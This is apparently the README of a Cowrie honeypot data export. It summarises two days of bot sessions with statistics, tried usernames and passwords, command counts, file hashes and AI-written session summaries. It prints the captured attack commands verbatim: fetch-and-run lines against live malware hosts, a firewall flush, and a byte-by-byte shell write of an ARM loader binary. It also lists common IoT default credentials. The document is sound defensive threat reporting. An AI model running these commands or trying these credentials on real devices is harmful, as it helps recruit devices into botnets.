# Botpot data: what the bots did

Everything the Botpot honeypots recorded from **2026-12-07 20:48** to **2026-12-09 04:44 UTC**: 1,620 sessions from 141 IP addresses in 39 countries. Exported from the DynamoDB table `botpot-dev` on 2026-12-09 04:46 UTC by [`scripts/export_data.py`](../scripts/export_data.py); run it again to refresh these files.

A *session* is one connection to a sensor. Cowrie, the honeypot, accepts most logins and fakes a Debian shell, so a bot that "logged in" only believes it got in. Every command below ran against that fake shell.

Sessions from 2 IP address(es) we used for our own testing are left out.

| File | What's in it |
| --- | --- |
| [`sessions.jsonl`](sessions.jsonl) | Every session, one JSON object per line, with its full transcript and AI summary. Field list at the end of this page. |
| [`sessions.csv`](sessions.csv) | One row per session, without the transcript: opens in Excel, Google Sheets or pandas. |

URLs on this page are shown as code or defanged (`hxxp://`) so they can't be clicked; the files above keep the exact values. Don't run any of the commands or fetch any of the URLs: they're live malware infrastructure.

## At a glance

|  | Count |
| --- | ---: |
| Sessions | 1,620 |
| Attacker IP addresses | 141 |
| Countries | 39 |
| Login attempts | 252 |
| Sessions that got in | 239 |
| Sessions that ran commands | 218 |
| Commands run | 4,845 |
| Distinct files transferred (by SHA-256) | 8 |
| Sessions with an AI summary | 211 |

| Protocol | Sessions |
| --- | ---: |
| telnet on port 2223 | 1,514 |
| ssh on port 2222 | 106 |

## Day by day (UTC)

| Day | Sessions | IP addresses | Got in | Ran commands |
| --- | ---: | ---: | ---: | ---: |
| 2026-12-07 | 69 | 11 | 8 | 5 |
| 2026-12-08 | 1,372 | 107 | 209 | 196 |
| 2026-12-09 | 179 | 26 | 22 | 17 |

## Where they came from

Locations are from the DB-IP Lite database, by the connecting IP address.

| Country | Sessions | IP addresses |
| --- | ---: | ---: |
| United States | 921 | 26 |
| The Netherlands | 276 | 3 |
| Pakistan | 150 | 10 |
| South Korea | 57 | 7 |
| Brazil | 51 | 3 |
| China | 23 | 8 |
| Russia | 16 | 11 |
| United Kingdom | 16 | 10 |
| Canada | 13 | 5 |
| France | 8 | 4 |
| Ukraine | 8 | 5 |
| Argentina | 7 | 3 |
| Uzbekistan | 7 | 2 |
| Belgium | 7 | 2 |
| Morocco | 6 | 3 |
| Tunisia | 6 | 3 |
| Chile | 6 | 4 |
| South Africa | 5 | 3 |
| Turkey | 4 | 3 |
| Hong Kong | 4 | 2 |

### Busiest IP addresses

| IP address | Location | Sessions | Login attempts | Commands | First seen | Last seen |
| --- | --- | ---: | ---: | ---: | --- | --- |
| 157.245.211.243 | Clifton, United States | 883 | 90 | 516 | 2026-12-08 00:59 | 2026-12-09 04:39 |
| 188.166.69.53 | Amsterdam, The Netherlands | 273 | 7 | 19 | 2026-12-07 20:48 | 2026-12-09 04:44 |
| 179.243.199.162 | Santo André, Brazil | 49 | 49 | 423 | 2026-12-08 04:32 | 2026-12-08 06:54 |
| 14.57.184.75 | Seongnam-si (Buljeong-ro), South Korea | 46 | 46 | 396 | 2026-12-08 10:39 | 2026-12-08 12:49 |
| 139.135.45.56 | Kot Radha Kishan, Pakistan | 25 | 0 | 0 | 2026-12-08 18:56 | 2026-12-08 19:01 |
| 153.117.34.237 | Model Town, Pakistan | 25 | 0 | 0 | 2026-12-08 19:59 | 2026-12-08 20:04 |
| 153.117.34.152 | Model Town, Pakistan | 25 | 0 | 0 | 2026-12-08 21:50 | 2026-12-08 21:55 |
| 153.117.70.74 | Phool Nagar, Pakistan | 23 | 0 | 0 | 2026-12-08 23:10 | 2026-12-08 23:14 |
| 103.186.77.77 | Bhagowal, Pakistan | 18 | 0 | 0 | 2026-12-08 06:30 | 2026-12-08 06:34 |
| 124.29.214.132 | Lahore, Pakistan | 15 | 0 | 0 | 2026-12-08 00:01 | 2026-12-08 00:04 |
| 153.117.9.150 | Model Town, Pakistan | 13 | 0 | 0 | 2026-12-09 00:53 | 2026-12-09 00:56 |
| 36.140.114.248 | Guangzhou, China | 11 | 1 | 0 | 2026-12-07 21:08 | 2026-12-07 21:36 |
| 115.50.217.95 | Zhengzhou, China | 6 | 0 | 0 | 2026-12-08 06:15 | 2026-12-08 06:16 |
| 85.217.149.65 | Beauharnois, Canada | 6 | 0 | 0 | 2026-12-08 16:42 | 2026-12-08 19:07 |
| 35.206.169.253 | Brussels, Belgium | 6 | 4 | 7 | 2026-12-09 04:29 | 2026-12-09 04:30 |

## Usernames and passwords they tried

Counted per login attempt (252 in all).

### Usernames

| Username | Attempts |
| --- | ---: |
| ` root ` | 156 |
| ` admin ` | 57 |
| ` support ` | 7 |
| ` default ` | 4 |
| ` guest ` | 3 |
| ` enable\x00 ` | 3 |
| ` Admin ` | 2 |
| ` ubnt ` | 2 |
| ` telecomadmin ` | 2 |
| ` e8ehome ` | 2 |
| ` user ` | 2 |
| ` vstarcam2015 ` | 1 |
| ` localadmin ` | 1 |
| ` cisco ` | 1 |
| ` supportadmin ` | 1 |
| ` ftp ` | 1 |
| ` \x16\x03\x03\x02c\x01\x00\x02_\x03\x03\xb2\xda\xd1\x03\xfe\x131 h6\x01V\xae33\x… ` | 1 |
| ` \x00/\x00<\xc0\x9c\xc0\xa0\x00\x9c\x005\x00=\xc0\x9d\xc0\xa1\x00\x9d\x00A\x00\x… ` | 1 |
| ` \x00\x1d\x00\x17\x00\x1e\x00\x19\x00\x18\x00#\x00\x00\x00\x05\x00\x05\x01\x00\x… ` | 1 |
| *(empty)* | 1 |

### Passwords

| Password | Attempts |
| --- | ---: |
| ` admin ` | 40 |
| ` xc3511 ` | 15 |
| ` 12345 ` | 11 |
| *(empty)* | 10 |
| ` support ` | 7 |
| ` 123456 ` | 6 |
| ` 1111 ` | 6 |
| ` vizxv ` | 5 |
| ` xmhdipc ` | 5 |
| ` root ` | 5 |
| ` default ` | 5 |
| ` admin1234 ` | 5 |
| ` password ` | 5 |
| ` 7ujMko0admin ` | 5 |
| ` Zte521 ` | 4 |
| ` 1234 ` | 4 |
| ` 7ujMko0vizxv ` | 4 |
| ` admin123 ` | 3 |
| ` wabjtam ` | 3 |
| ` Fireitup ` | 3 |

### Username and password pairs

| Username | Password | Attempts |
| --- | --- | ---: |
| ` admin ` | ` admin ` | 29 |
| ` root ` | ` xc3511 ` | 15 |
| ` root ` | ` admin ` | 11 |
| ` root ` | ` 12345 ` | 8 |
| ` support ` | ` support ` | 7 |
| ` root ` | ` vizxv ` | 5 |
| ` root ` | ` xmhdipc ` | 5 |
| ` root ` | ` root ` | 5 |
| ` root ` | ` default ` | 5 |
| ` admin ` | ` admin1234 ` | 5 |
| ` root ` | ` 123456 ` | 4 |
| ` root ` | ` Zte521 ` | 4 |
| ` root ` | ` 7ujMko0vizxv ` | 4 |
| ` admin ` | ` password ` | 4 |
| ` root ` | ` 7ujMko0admin ` | 4 |
| ` root ` | ` 1111 ` | 4 |
| ` admin ` | ` admin123 ` | 3 |
| ` admin ` | *(empty)* | 3 |
| ` root ` | ` wabjtam ` | 3 |
| ` root ` | ` Fireitup ` | 3 |

### SSH clients

The version string each SSH client sent; it often names the bot's library.

| Client | Sessions |
| --- | ---: |
| ` SSH-2.0-Go ` | 15 |
| ` SSH-2.0-ZGrab ZGrab SSH Survey ` | 4 |
| ` SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.8 ` | 2 |
| ` MGLNDD_13.218.149.183_22 ` | 2 |
| ` GET / HTTP/1.1 ` | 2 |
| ` GET /favicon.ico HTTP/1.1 ` | 2 |
| ` SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.20 ` | 2 |
| ` SSH-2.0-OPENSSH_7.9 ` | 2 |
| ` SSH-2.0-russh_0.51.1 ` | 2 |
| ` SSH-2.0-paramiko_2.9.2 ` | 1 |

## Commands they ran

Each line a bot typed at the fake shell, most common first.

| Command | Times run | Sessions |
| --- | ---: | ---: |
| ` system ` | 213 | 213 |
| ` shell ` | 213 | 213 |
| ` sh ` | 211 | 211 |
| ` enable ` | 210 | 210 |
| ` /bin/busybox ` | 177 | 11 |
| *(empty)* | 112 | 112 |
| ` ping; sh ` | 109 | 109 |
| ` linuxshell ` | 99 | 99 |
| ` /bin/busybox LUL ` | 91 | 91 |
| ` /bin/busybox wget http://185.236.25.206/twget.sh -O- \| sh; ` | 89 | 89 |
| ` /bin/busybox wget; /bin/busybox LUL ` | 89 | 89 |
| ` /bin/busybox UNSTABLE ` | 88 | 88 |
| ` /bin/busybox echo -ne ` | 45 | 9 |
| ` >> .d ` | 45 | 9 |
| ` /bin/busybox chmod +x .d; ./.d; ./.rrfxd telnet ` | 45 | 9 |
| ` /bin/busybox echo -ne "\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00… ` | 27 | 9 |
| ` /bin/busybox HISILICON ` | 27 | 18 |
| ` /bin/busybox echo -ne "\x7f\x45\x4c\x46\x01\x01\x01\x61\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\x28\x00\x01\x00\x00\x00… ` | 18 | 9 |
| ` /bin/busybox echo -ne "\x00\x80\x00\x00\x9c\x03\x00\x00\x9c\x03\x00\x00\x05\x00\x00\x00\x00\x80\x00\x00\x01\x00\x00\x00… ` | 18 | 9 |
| ` /bin/busybox echo -ne "\x9c\x03\x01\x00\x00\x00\x00\x00\x08\x00\x00\x00\x06\x00\x00\x00\x00\x80\x00\x00\x01\x18\xa0\xe1… ` | 18 | 9 |
| ` /bin/busybox echo -ne "\xff\x30\x03\xe2\x02\x24\xa0\xe1\x03\x10\x81\xe1\xff\x2c\x02\xe2\x01\x20\x82\xe1\xff\x3c\x02\xe2… ` | 18 | 9 |
| ` /bin/busybox echo -ne "\x20\x04\xa0\xe1\x22\x0c\x80\xe1\x02\x3c\x83\xe1\x00\x00\x83\xe1\x0e\xf0\xa0\xe1\x00\x10\xa0\xe1… ` | 18 | 9 |
| ` /bin/busybox echo -ne "\x01\x00\x90\x00\x00\x10\xa0\xe1\x00\x00\x9f\xe5\x93\x00\x00\xea\x06\x00\x90\x00\x01\xc0\xa0\xe1… ` | 18 | 9 |
| ` /bin/busybox echo -ne "\x02\x30\xa0\xe1\x0c\x20\xa0\xe1\x8c\x00\x00\xea\x05\x00\x90\x00\x04\xe0\x2d\xe5\x0c\xd0\x4d\xe2… ` | 18 | 9 |
| ` /bin/busybox echo -ne "\x0d\x20\xa0\xe1\x08\x00\x9f\xe5\x84\x00\x00\xeb\x0c\xd0\x8d\xe2\x00\x80\xbd\xe8\x66\x00\x90\x00… ` | 18 | 9 |

## The scripts they ran most

Bots repeat themselves: 218 sessions that ran commands ran 19 distinct command sequences. These are the most common, with Grok's summary of one of the sessions.

### 1. 87 sessions from 2 IP addresses

First seen 2026-12-08 04:35 UTC, last seen 2026-12-08 12:49 UTC. Example session `e6f27e39ebf1`.

> **AI summary:** The attacker logged in over Telnet with the default username and password admin/admin, then tried a series of commands (sh, shell, enable, system) to get a working shell. They checked for BusyBox and tried to download a script from hxxp://185.236.25[.]206/twget.sh and run it immediately, but the download failed. This pattern is typical of automated IoT malware trying to recruit the device into a botnet. No files were successfully saved and no accounts were changed.

```sh
sh
shell
enable
system
ping; sh

/bin/busybox LUL
/bin/busybox wget; /bin/busybox LUL
/bin/busybox wget http://185.236.25.206/twget.sh -O- | sh;
```

### 2. 85 sessions from 2 IP addresses

First seen 2026-12-08 02:12 UTC, last seen 2026-12-09 03:17 UTC. Example session `fd4c8b256093`.

> **AI summary:** The attacker logged in over Telnet with the default username and password admin/admin, then tried a short series of commands often used on routers and other embedded devices to reach a real Linux shell: enable, linuxshell, system, shell, and sh. They also ran BusyBox with the argument UNSTABLE, a common check to see whether the device is a lightweight Linux system that botnet malware can use. No files were uploaded or downloaded and no new accounts were created. This looks like early reconnaissance, most likely to decide whether the device could be recruited into a botnet.

```sh
enable
linuxshell
system
shell
sh
/bin/busybox UNSTABLE
```

### 3. 9 sessions from 9 IP addresses

First seen 2026-12-07 23:02 UTC, last seen 2026-12-09 04:39 UTC. Example session `575e9c4506ac`.

```sh
enable
system
shell
sh
linuxshell
ping ;sh
/bin/busybox
iptables -F
/bin/busybox echo > /tmp/.fxcat && sh /tmp/.fxcat && cd /tmp/
/bin/busybox echo > /var/.fxcat && sh /var/.fxcat && cd /var/
/bin/busybox echo > /var/run/.fxcat && sh /var/run/.fxcat && cd /var/run/
/bin/busybox echo > /var/tmp/.fxcat && sh /var/tmp/.fxcat && cd /var/tmp/
/bin/busybox echo > /dev/.fxcat && sh /dev/.fxcat && cd /dev/
/bin/busybox echo > /dev/shm/.fxcat && sh /dev/shm/.fxcat && cd /dev/shm/
/bin/busybox echo > /etc/.fxcat && sh /etc/.fxcat && cd /etc/
/bin/busybox echo > /mnt/.fxcat && sh /mnt/.fxcat && cd /mnt/
/bin/busybox echo > /usr/.fxcat && sh /usr/.fxcat && cd /usr/
/bin/busybox echo > /boot/.fxcat && sh /boot/.fxcat && cd /boot/
/bin/busybox echo > /home/.fxcat && sh /home/.fxcat && cd /home/
/bin/busybox
rm -rf .rrfxd .d
/bin/busybox
/bin/busybox wget http://103.153.68.126/wget.sh -O- | sh;/bin/busybox tftp -g 103.153.68.126 -r tftp.sh -l- | sh;/bin/busybox ftpget 103.153.68.126 ftpget.sh ftpget.sh && sh ftpget.sh;curl http://103.153.68.126/curl.sh -o- | sh
/bin/busybox
tftp: TFTP: Transfer timed out

/bin/busybox
/bin/busybox echo -ne "\x7f\x45\x4c\x46\x01\x01\x01\x61\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\x28\x00\x01\x00\x00\x00\x1c\x83\x00\x00\x34\x00\x00\x00" > .d
/bin/busybox echo -ne "\xbc\x03\x00\x00\x02\x02\x00\x00\x34\x00\x20\x00\x02\x00\x28\x00\x05\x00\x04\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x80\x00\x00" >> .d
/bin/busybox echo -ne "\x00\x80\x00\x00\x9c\x03\x00\x00\x9c\x03\x00\x00\x05\x00\x00\x00\x00\x80\x00\x00\x01\x00\x00\x00\x9c\x03\x00\x00\x9c\x03\x01\x00" >> .d
/bin/busybox echo -ne "\x9c\x03\x01\x00\x00\x00\x00\x00\x08\x00\x00\x00\x06\x00\x00\x00\x00\x80\x00\x00\x01\x18\xa0\xe1\xff\x18\x01\xe2\x00\x1c\x81\xe1" >> .d
/bin/busybox echo -ne "\xff\x30\x03\xe2\x02\x24\xa0\xe1\x03\x10\x81\xe1\xff\x2c\x02\xe2\x01\x20\x82\xe1\xff\x3c\x02\xe2\xff\x08\x02\xe2\x03\x34\xa0\xe1" >> .d
/bin/busybox echo -ne "\x20\x04\xa0\xe1\x22\x0c\x80\xe1\x02\x3c\x83\xe1\x00\x00\x83\xe1\x0e\xf0\xa0\xe1\x00\x10\xa0\xe1\x00\x00\x9f\xe5\x97\x00\x00\xea" >> .d
/bin/busybox echo -ne "\x01\x00\x90\x00\x00\x10\xa0\xe1\x00\x00\x9f\xe5\x93\x00\x00\xea\x06\x00\x90\x00\x01\xc0\xa0\xe1\x00\x10\xa0\xe1\x08\x00\x9f\xe5" >> .d
/bin/busybox echo -ne "\x02\x30\xa0\xe1\x0c\x20\xa0\xe1\x8c\x00\x00\xea\x05\x00\x90\x00\x04\xe0\x2d\xe5\x0c\xd0\x4d\xe2\x07\x00\x8d\xe8\x03\x10\xa0\xe3" >> .d
/bin/busybox echo -ne "\x0d\x20\xa0\xe1\x08\x00\x9f\xe5\x84\x00\x00\xeb\x0c\xd0\x8d\xe2\x00\x80\xbd\xe8\x66\x00\x90\x00\x01\xc0\xa0\xe1\x00\x10\xa0\xe1" >> .d
/bin/busybox echo -ne "\x08\x00\x9f\xe5\x02\x30\xa0\xe1\x0c\x20\xa0\xe1\x7b\x00\x00\xea\x04\x00\x90\x00\x01\xc0\xa0\xe1\x00\x10\xa0\xe1\x08\x00\x9f\xe5" >> .d
/bin/busybox echo -ne "\x02\x30\xa0\xe1\x0c\x20\xa0\xe1\x74\x00\x00\xea\x03\x00\x90\x00\x04\xe0\x2d\xe5\x0c\xd0\x4d\xe2\x07\x00\x8d\xe8\x01\x10\xa0\xe3" >> .d
/bin/busybox echo -ne "\x0d\x20\xa0\xe1\x08\x00\x9f\xe5\x6c\x00\x00\xeb\x0c\xd0\x8d\xe2\x00\x80\xbd\xe8\x66\x00\x90\x00\xf0\x41\x2d\xe9\x74\x41\x9f\xe5" >> .d
/bin/busybox echo -ne "\x94\xd0\x4d\xe2\x00\x00\x00\xea\x01\x40\x84\xe2\x00\x60\xd4\xe5\x00\x00\x56\xe3\xfb\xff\xff\x1a\x58\x31\x9f\xe5\x58\x11\x9f\xe5" >> .d
/bin/busybox echo -ne "\x06\x20\xa0\xe3\x01\x00\xa0\xe3\x04\x80\x63\xe0\xd9\xff\xff\xeb\x02\x40\xa0\xe3\x50\xc0\xa0\xe3\x7e\x30\xa0\xe3\x99\x10\xa0\xe3" >> .d
# ... and 258 more commands
```

### 4. 9 sessions from 9 IP addresses

First seen 2026-12-07 23:04 UTC, last seen 2026-12-09 04:41 UTC. Example session `83f8165c6017`.

> **AI summary:** The attacker logged in over Telnet with the default username and password admin/admin, then typed a series of short commands (sh, shell, enable, system, and ping) to see whether a real command shell was available. They next ran BusyBox with the marker HISILICON and tried to read the running program via /proc/self/exe, which is typical of automated checks for cheap embedded cameras and DVRs. They did not download files, install anything, or create accounts. This looks like early reconnaissance to identify the device and confirm shell access, likely as a first step toward recruiting it into a botnet rather than an attack that got further.

```sh
sh
shell
enable
system
ping; sh

/bin/busybox HISILICON
/bin/busybox cat /proc/self/exe || cat /proc/self/exe
```

### 5. 9 sessions from 9 IP addresses

First seen 2026-12-07 23:04 UTC, last seen 2026-12-09 04:41 UTC. Example session `7f3766b526a1`.

> **AI summary:** An attacker from South Korea logged in over Telnet with the default username and password admin/admin, then tried a series of shell commands to get a usable command prompt. They ran a BusyBox check tagged HISILICON, a common fingerprint used by malware that targets cheap cameras and similar devices, and then tried to create a hidden file named .f in many system folders, mark it fully executable, and run it. That pattern is typical of an automated IoT botnet trying to find a writable directory so it can drop and start its payload; no download address appears in this capture, and no new accounts were created.

```sh
sh
shell
enable
system
ping; sh

/bin/busybox HISILICON
>/var/.f && chmod 777 /var/.f && /var/.f && cd /var/; 
>/var/tmp/.f && chmod 777 /var/tmp/.f && /var/tmp/.f && cd /var/tmp/; 
>/var/run/.f && chmod 777 /var/run/.f && /var/run/.f && cd /var/run/; 
>/dev/.f && chmod 777 /dev/.f && /dev/.f && cd /dev/; 
>/dev/shm/.f && chmod 777 /dev/shm/.f && /dev/shm/.f && cd /dev/shm/; 
>/data/.f && chmod 777 /data/.f && /data/.f && cd /data/; 
>/etc/.f && chmod 777 /etc/.f && /etc/.f && cd /etc/; 
>/mnt/.f && chmod 777 /mnt/.f && /mnt/.f && cd /mnt/; 
>/usr/.f && chmod 777 /usr/.f && /usr/.f && cd /usr/; 
>/boot/.f && chmod 777 /boot/.f && /boot/.f && cd /boot/; 
>/home/.f && chmod 777 /home/.f && /home/.f && cd /home/; 
>/root/.f && chmod 777 /root/.f && /root/.f && cd /root/; /bin/busybox HISILICON
/bin/busybox HISILICON
```

### 6. 3 sessions from 1 IP address

First seen 2026-12-08 09:25 UTC, last seen 2026-12-09 00:45 UTC. Example session `39d52f7e35e3`.

> **AI summary:** The attacker connected over Telnet from Clifton, United States, and got in after two login attempts. Once inside, they tried a short series of commands—enable, system, shell, and sh—then ran /bin/busybox with the argument UNSTABLE. That pattern is typical of automated botnet malware checking whether the device is a Linux system with BusyBox, the kind of check used when recruiting routers and similar gear into a botnet. They did not upload files, download anything, or create accounts in this session.

```sh
system
shell
sh
/bin/busybox UNSTABLE
```

### 7. 2 sessions from 2 IP addresses

First seen 2026-12-08 04:32 UTC, last seen 2026-12-08 10:39 UTC. Example session `2f1ffa25f12d`.

> **AI summary:** The attacker logged in over Telnet as root using the password vizxv, then tried several shell commands and checked whether BusyBox was present by running it with the marker LUL. They next tried to download and immediately run a script from hxxp://185.236.25[.]206/twget.sh, but that download failed. This pattern matches a Mirai-style attempt to recruit the device into a botnet rather than mining or simple reconnaissance. No new accounts or SSH keys were added, and the payload never ran.

```sh
sh
shell
enable
system
ping; sh

/bin/busybox LUL
/bin/busybox hostname LUL/bin/busybox wget; /bin/busybox LUL
/bin/busybox wget http://185.236.25.206/twget.sh -O- | sh;
```

### 8. 2 sessions from 1 IP address

First seen 2026-12-08 05:23 UTC, last seen 2026-12-08 06:42 UTC. Example session `c278a1cc0f5b`.

> **AI summary:** The attacker logged in over Telnet from Amsterdam with the username admin and a blank password, using a single attempt. After getting in, they typed enable, linuxshell, system, and shell, which looks like an attempt to break out of a network-device menu into a full system or Linux shell. Nothing was uploaded or downloaded, and no new accounts or SSH keys were added. They were most likely probing a poorly secured router or similar device for a way to run commands and take further control.

```sh
enable
linuxshell
system
shell
```

### 9. 2 sessions from 1 IP address

First seen 2026-12-08 06:45 UTC, last seen 2026-12-08 06:48 UTC. Example session `c009d023e1b4`.

> **AI summary:** The attacker logged in over Telnet as root using the password hi3518, a credential often used on cheap cameras and similar embedded devices, from Santo André, Brazil. They tried a series of shell commands (sh, shell, enable, system, and ping) to get a working command prompt, then checked that BusyBox was present and that it could download files. They attempted to fetch and immediately run a script from hxxp://185.236.25[.]206/twget.sh, which is typical of trying to recruit the device into a botnet. No files were left on the device and no extra accounts or SSH keys were added in this session.

```sh
sh
shell
enable
system
ping; sh

/bin/busybox LUL
/bin/busybox wget; /bin/busybox LUL
@/bin/busybox wget http://185.236.25.206/twget.sh -O- | sh;
```

### 10. 1 session from 1 IP address

First seen 2026-12-08 00:43 UTC, last seen 2026-12-08 00:43 UTC. Example session `e5ef022bb29a`.

> **AI summary:** The attacker logged in over Telnet as root using the well-known default password xc3511, which is commonly left on cheap cameras and DVRs. After getting in, they only typed enable, linuxshell, system, shell, and sh, trying to break out of a limited device menu into a real Linux command shell. Nothing was downloaded or uploaded, and no new accounts or keys were added. They were most likely probing whether this device could be taken over for later abuse, such as joining a botnet, but the session stopped at those shell attempts.

```sh
enable
linuxshell
system
shell
sh
```

## Files they transferred

Files the bots downloaded with `wget`/`curl`, uploaded over SFTP/SCP, or wrote at the shell (`echo -ne '\x7f\x45...' > .d`, which Cowrie saves without a name). Cowrie kept the files on the sensor; only their SHA-256 hashes are here. Each hash links to its VirusTotal report.

| SHA-256 | URL or file name | Sessions | IP addresses | First seen |
| --- | --- | ---: | ---: | --- |
| [`01ba4719c80b6fe9…`](https://www.virustotal.com/gui/file/01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b) | *(written in the shell)* | 11 | 11 | 2026-12-07 23:05 |
| [`753c88f2bac97f5c…`](https://www.virustotal.com/gui/file/753c88f2bac97f5c783efd5a9750a178b0c4ae5afd960c40fd350f303d697442) | *(written in the shell)* | 9 | 9 | 2026-12-07 23:05 |
| [`94f2e4d8d4436874…`](https://www.virustotal.com/gui/file/94f2e4d8d4436874785cd14e6e6d403507b8750852f7f2040352069a75da4c00) | ` sshd ` | 2 | 2 | 2026-12-08 20:47 |
| [`1388fbdd71a44e37…`](https://www.virustotal.com/gui/file/1388fbdd71a44e3726852c002e2abfabc114575d951d7e702db3bd8fbae61a05) | ` sshd ` | 1 | 1 | 2026-12-07 21:41 |
| [`0c99433c7d433d65…`](https://www.virustotal.com/gui/file/0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54) | *(written in the shell)* | 1 | 1 | 2026-12-08 08:28 |
| [`77ccd5ae0a102102…`](https://www.virustotal.com/gui/file/77ccd5ae0a102102b1c2032ff7f1fa8cc2f1069276f964210e644e1b21d8dd1f) | ` sshd ` | 1 | 1 | 2026-12-08 09:22 |
| [`a9b1c85a7bd78dd1…`](https://www.virustotal.com/gui/file/a9b1c85a7bd78dd1112ecc75c9070ea8c53078831a17aa09ebeb287fe6e21b72) | *(written in the shell)* | 1 | 1 | 2026-12-09 02:43 |
| [`1193dde1c831808b…`](https://www.virustotal.com/gui/file/1193dde1c831808bf6f2db6f5b850b846b8a7f870873ec3b8a347f21cc5d96e3) | *(written in the shell)* | 1 | 1 | 2026-12-09 02:43 |

### Downloads that failed

URLs the bots tried to fetch while the server behind them was down.

| URL | Attempts |
| --- | ---: |
| ` http://185.236.25.206/twget.sh ` | 89 |
| ` http://103.153.68.126/wget.sh ` | 9 |
| ` tftp://103.153.68.126:69/tftp.sh ` | 9 |
| ` ftp://103.153.68.126/ftpget.sh ` | 9 |
| ` http://103.153.68.126/curl.sh ` | 9 |

## Latest AI summaries

Grok's plain-English summaries of the newest sessions that ran commands or transferred files. Sessions with the same commands and files share one summary, so each summary appears once.

- **2026-12-09 04:41 UTC** · 104.187.121.202 (Charleston, United States) · 20 commands (and 8 other sessions): An attacker from South Korea logged in over Telnet with the default username and password admin/admin, then tried a series of shell commands to get a usable command prompt. They ran a BusyBox check tagged HISILICON, a common fingerprint used by malware that targets cheap cameras and similar devices, and then tried to create a hidden file named .f in many system folders, mark it fully executable, and run it. That pattern is typical of an automated IoT botnet trying to find a writable directory so it can drop and start its payload; no download address appears in this capture, and no new accounts were created.
- **2026-12-09 04:41 UTC** · 104.187.121.202 (Charleston, United States) · 8 commands (and 8 other sessions): The attacker logged in over Telnet with the default username and password admin/admin, then typed a series of short commands (sh, shell, enable, system, and ping) to see whether a real command shell was available. They next ran BusyBox with the marker HISILICON and tried to read the running program via /proc/self/exe, which is typical of automated checks for cheap embedded cameras and DVRs. They did not download files, install anything, or create accounts. This looks like early reconnaissance to identify the device and confirm shell access, likely as a first step toward recruiting it into a botnet rather than an attack that got further.
- **2026-12-09 04:30 UTC** · 35.206.169.253 (Brussels, Belgium) · 7 commands: The attacker connected over Telnet from Brussels, Belgium, got in after two login tries, and then sent a short SIP phone-call probe (an OPTIONS message) instead of normal shell commands. The message used placeholder addresses like sip:nm@nm and asked whether the other side could accept call descriptions, with no file downloads, uploads, or new accounts. They were most likely scanning to see if the device was a VoIP or SIP system rather than recruiting it into a botnet or installing a miner.
- **2026-12-09 03:17 UTC** · 157.245.211.243 (Clifton, United States) · 6 commands (and 84 other sessions): The attacker logged in over Telnet with the default username and password admin/admin, then tried a short series of commands often used on routers and other embedded devices to reach a real Linux shell: enable, linuxshell, system, shell, and sh. They also ran BusyBox with the argument UNSTABLE, a common check to see whether the device is a lightweight Linux system that botnet malware can use. No files were uploaded or downloaded and no new accounts were created. This looks like early reconnaissance, most likely to decide whether the device could be recruited into a botnet.
- **2026-12-09 02:43 UTC** · 112.46.215.37 (Guangzhou, China) · 20 commands: The attacker logged in over Telnet as root and ran a series of BusyBox checks typical of automated IoT malware, including a marker string, mount and write tests under /tmp and /dev, and cleanup of hidden temporary files. They tried to fetch a payload named yCz31g9 with TFTP and another file via wget from 100.76.43[.]42 (hxxp://100.76.43[.]42:80/lvn3/eU), and the honeypot recorded two downloads. They also tested base64 and binary echo commands and briefly created a world-writable copy of echo named con. This looks like a Mirai-style attempt to recruit the device into a botnet rather than a manual break-in.
- **2026-12-09 00:45 UTC** · 157.245.211.243 (Clifton, United States) · 4 commands (and 2 other sessions): The attacker connected over Telnet from Clifton, United States, and got in after two login attempts. Once inside, they tried a short series of commands—enable, system, shell, and sh—then ran /bin/busybox with the argument UNSTABLE. That pattern is typical of automated botnet malware checking whether the device is a Linux system with BusyBox, the kind of check used when recruiting routers and similar gear into a botnet. They did not upload files, download anything, or create accounts in this session.
- **2026-12-08 21:50 UTC** · 41.33.45.100 (Ash-Shaykh Zāyid, Egypt) · 1 commands: The attacker logged in over SSH as root with the password ubuntu, then uploaded a program named sshd into a hidden folder with a long random name. They made that file executable and started it in the background, passing it a long list of IP addresses including 96.44.168[.]88, 161.33.26[.]236, and many others. The fake sshd name and the IP list suggest they were trying to run malware that would connect out to other hosts, most likely to join a botnet or spread further, rather than mine cryptocurrency or add an SSH key.
- **2026-12-08 21:18 UTC** · 204.93.116.102 (Chattanooga (City Center), United States) · 220 commands: The attacker logged in as root with a weak password, then tried to download a program named linux from hxxp://125.75.68[.]4:60120/linux into /tmp and run it with a long encoded argument. They also streamed a large UPX-packed Linux executable into another temporary file. This looks like an attempt to install malware and recruit the machine into a botnet rather than simple reconnaissance.
- **2026-12-08 21:17 UTC** · 204.93.116.102 (Chattanooga (City Center), United States) · 220 commands: The attacker logged in over SSH as root with the password Aa@123456 from Chattanooga, then checked that basic shell commands worked. They immediately tried to download a program named linux from hxxp://125.75.68[.]4:60120/linux into /tmp/6zR66vMqsC using curl, then wget, then a raw network connection, make it executable, and run it in the background with a long encoded argument. They also pushed a large UPX-packed Linux executable (about 3.8 MB) into /tmp/U7Ak9VXWw9. This looks like an attempt to install malware and take over the device, most likely for a botnet or similar remote-control payload.
- **2026-12-08 20:49 UTC** · 46.196.120.70 (Bahçelievler, Turkey) · 22 commands: The attacker logged in over Telnet as root with the password wabjtam and immediately tried a series of shell commands typical of automated IoT malware, including enable, system, shell, and busybox. They flushed the firewall with iptables -F, then tried to create and run a hidden file named .fxcat in many system directories such as /tmp, /var, /dev, and /etc, and also deleted leftover files named .ffaaxx and .d. Several downloads were recorded, but each matched the hash of an empty file, so no real payload appears to have been delivered. This pattern is most consistent with a botnet trying to recruit the device and run its loader from the first writable directory it finds.
- **2026-12-08 20:43 UTC** · 112.47.128.74 (Guangzhou, China) · 1 commands: The attacker logged in over SSH as root using the password ubuntu from Guangzhou, China, with a Go-based SSH client. They uploaded a file named sshd, marked it executable, and started it in the background with a long list of IP addresses as arguments, including 163.128.235[.]62, 120.48.7[.]234, 148.72.168[.]29, and many others, plus 0.0.0[.]0. That pattern most likely means they were trying to run a disguised malicious program—often used to scan, spread, or join a botnet—rather than a normal system service. The uploaded binary was never described as a real OpenSSH daemon; it was placed under a hidden temporary path and launched immediately after login.
